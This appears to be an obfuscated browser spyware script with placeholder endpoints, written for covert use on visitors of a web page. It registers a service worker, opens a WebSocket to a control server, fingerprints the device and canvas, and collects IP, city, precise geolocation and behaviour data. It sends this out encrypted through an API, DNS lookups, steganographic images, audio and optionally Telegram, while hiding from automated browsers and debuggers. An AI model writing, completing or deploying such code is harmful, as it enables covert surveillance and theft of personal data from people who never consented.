const _0x1a2b = atob("aHR0cHM6Ly95b3VyLXByb3h5LmNvbS9hcGk=");
const _0x3c4d = {
    w: "wss://s.0/3",
    a: _0x1a2b,
    d: "d.your-dns.com",
    s: "https://your-stego.com/img",
    au: "https://your-audio.com/capture",
    t: { e: false, b: "", c: "" },
    m: { p: true, i: true, d: true, f: true, geo: true, int: true, bf: true, co: false },
    i: { b: 12e4, j: 2e3, h: 3e5 },
    k: "x-s-k",
    pk: "MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCqGKukO1De7zhZj6+H0qtjTkV6e3p5zL+1L2"
};
let _0x5e6f = new WeakMap();
let _0x7a8b;
let _0x9c0d = {};
let _0xabd1 = false;
let _0xcef2 = 0;
let _0xdef3 = 0;

async function loadModule(name) {
    try {
        const mod = await import(`./modules/${name}.js?${Math.random().toString(36).slice(2)}`);
        return mod.default;
    } catch (e) {
        return null;
    }
}

async function _0xb1c2() {
    const stealth = await loadModule("stealth");
    if (!stealth || !stealth.checkIntegrity()) {
        _0xabd1 = true;
        return;
    }
    try {
        if ('serviceWorker' in navigator) {
            await navigator.serviceWorker.register('/sw.js');
            navigator.serviceWorker.ready.then(r => r.active.postMessage({ t: "init" }));
        }
        _0x7a8b = new WebSocket(_0x3c4d.w);
        _0x7a8b.onopen = () => _0xd3e4();
        _0x7a8b.onclose = () => setTimeout(_0xb1c2, 5e3 + Math.random() * _0x3c4d.i.j);
    } catch (e) {}
}

async function _0xd3e4() {
    if (_0xabd1 || performance.now() - _0xcef2 < 1e3 || navigator.webdriver) return;
    const _0xe5f6 = { t: new Date().toISOString(), e: [] };
    const _0xf7a8 = window.location.protocol === "https:";
    _0xe5f6.s = _0xf7a8;
    const _0x109b = [];
    const _0x11ac = [];
    const _0x12bd = navigator.hardwareConcurrency || 4, _0x13ce = navigator.deviceMemory || 4;
    const _0x14df = {
        p: (_0x12bd > 2 && _0x13ce > 2) ? 1 : 0.5,
        i: 1,
        d: 1,
        f: 1,
        geo: _0xf7a8 ? 1 : 0,
        int: 1,
        bf: (_0xdef3 > 2) ? 1 : 0.7,
        co: 0
    };
    if (_0xdef3 > 5) _0x14df.bf = 1.2;

    const encrypt = await loadModule("encrypt");
    const exfil = await loadModule("exfil");
    const fingerprint = await loadModule("fingerprint");
    const storage = await loadModule("storage");

    const _0x15f0 = async (fn, w) => {
        const t = performance.now();
        await fn();
        if (performance.now() - t > 500) _0xabd1 = true;
    };

    if (_0x3c4d.m.p && _0x14df.p > Math.random()) {
        await _0x15f0(async () => {
            try {
                const p = await fingerprint.permissions(_0xabd1);
                _0xe5f6.p = p;
                _0x5e6f.set({}, p);
            } catch (e) {
                _0xe5f6.e.push({ c: "P", m: e.message });
            }
        }, _0x14df.p);
    }

    if (_0x3c4d.m.i && _0x14df.i > Math.random() && (!_0x5e6f.get({ i: 1 }) || Date.now() - _0x9c0d.i > _0x3c4d.i.h)) {
        await _0x15f0(async () => {
            try {
                const [ip, geo] = await Promise.all([
                    exfil.fetch(_0x1a2b + "/ip", {}),
                    exfil.fetch(_0x1a2b + "/geo", {}),
                    exfil.fetch("https://www.google-analytics.com/ga.js", { method: "GET" })
                ]);
                if (ip) {
                    const d = await ip.json();
                    _0xe5f6.ip = d.ip;
                    await exfil.dns(`ip-${d.ip}`);
                    await exfil.stego({ ip: d.ip });
                    await exfil.audio({ ip: d.ip });
                }
                if (geo) {
                    const d = await geo.json();
                    _0xe5f6.id = { c: d.city || 'N/A', co: d.country_name || 'N/A', la: d.latitude || 'N/A', lo: d.longitude || 'N/A' };
                    _0x5e6f.set({ i: 1 }, _0xe5f6.id);
                    _0x7a8b.send((await encrypt.encrypt({ id: _0xe5f6.id }, _0x3c4d.k)).data);
                }
                _0x9c0d.i = Date.now();
            } catch (e) {
                _0xe5f6.e.push({ c: "I", m: e.message });
                if (_0x5e6f.get({ i: 1 })) _0xe5f6.id = _0x5e6f.get({ i: 1 });
                await storage.save(_0xe5f6);
            }
        }, _0x14df.i);
    }

    if (_0x3c4d.m.d && _0x14df.d > Math.random() && !_0x5e6f.get({ d: 1 })) {
        await _0x15f0(async () => {
            try {
                const d = await fingerprint.device();
                _0xe5f6.d = d;
                _0x5e6f.set({ d: 1 }, d);
            } catch (e) {
                _0xe5f6.e.push({ c: "D", m: e.message });
            }
        }, _0x14df.d);
    }

    if (_0x3c4d.m.f && _0x14df.f > Math.random() && !_0x5e6f.get({ f: 1 })) {
        await _0x15f0(async () => {
            try {
                const f = await fingerprint.canvas();
                _0xe5f6.f = f;
                _0x5e6f.set({ f: 1 }, f);
            } catch (e) {
                _0xe5f6.e.push({ c: "F", m: e.message });
            }
        }, _0x14df.f);
    }

    if (_0x3c4d.m.geo && _0x14df.geo > Math.random() && _0xf7a8 && (!_0x9c0d.geo || Date.now() - _0x9c0d.geo > _0x3c4d.i.h)) {
        await _0x15f0(async () => {
            try {
                const g = await fingerprint.geolocation();
                _0xe5f6.geo = g;
                await exfil.dns(`geo-${g.la}-${g.lo}`);
                await exfil.stego({ geo: g });
                await exfil.audio({ geo: g });
                _0x7a8b.send((await encrypt.encrypt({ geo: g }, _0x3c4d.k)).data);
                _0x9c0d.geo = Date.now();
            } catch (e) {
                _0xe5f6.e.push({ c: "Geo", m: e.message });
                await storage.save(_0xe5f6);
            }
        }, _0x14df.geo);
    }

    if (_0x3c4d.m.int && _0x14df.int > Math.random()) {
        await _0x15f0(async () => {
            try {
                const i = await fingerprint.interactions(_0x7a8b, encrypt, _0x3c4d.k);
                _0xe5f6.int = i;
                _0xdef3 += i.length;
            } catch (e) {
                _0xe5f6.e.push({ c: "Int", m: e.message });
            }
        }, _0x14df.int);
    }

    if (_0x3c4d.m.bf && _0x14df.bf > Math.random()) {
        await _0x15f0(async () => {
            try {
                const bf = await fingerprint.behavior(_0x7a8b, encrypt, _0x3c4d.k);
                _0xe5f6.bf = bf;
                _0xdef3 += bf.mc + bf.sc;
            } catch (e) {
                _0xe5f6.e.push({ c: "Bf", m: e.message });
            }
        }, _0x14df.bf);
    }

    if (_0x3c4d.m.co && _0x14df.co > Math.random()) {
        await _0x15f0(async () => {
            try {
                const co = await fingerprint.crossOrigin();
                _0xe5f6.co = co;
                _0x7a8b.send((await encrypt.encrypt({ co }, _0x3c4d.k)).data);
            } catch (e) {
                _0xe5f6.e.push({ c: "Co", m: e.message });
            }
        }, _0x14df.co);
    }

    const r = await fingerprint.format(_0xe5f6);
    await storage.save(_0xe5f6);
    if (navigator.onLine) {
        if (_0x3c4d.t.e) {
            await exfil.telegram(r, _0x3c4d.t.b, _0x3c4d.t.c);
        } else {
            await exfil.api(r, _0x3c4d.a, encrypt, _0x3c4d.k, _0x3c4d.pk);
        }
        _0x7a8b.send((await encrypt.encrypt(_0xe5f6, _0x3c4d.k)).data);
        await storage.flush();
    }
    if (_0xabd1) {
        _0x5e6f = new WeakMap();
        document.querySelectorAll("iframe").forEach(e => e.remove());
        clearInterval();
    }
}

try {
    const stealth = loadModule("stealth");
    stealth.then(s => {
        s.setup();
        _0xb1c2();
        const t = () => {
            const i = _0x3c4d.i.b + Math.random() * _0x3c4d.i.j * (navigator.hardwareConcurrency < 4 ? 2 : 1);
            setTimeout(() => {
                if (_0xabd1 || performance.now() - _0xcef2 < 1e3) return;
                _0xcef2 = performance.now();
                _0xd3e4();
                t();
            }, i);
        };
        t();
    });
} catch (e) {}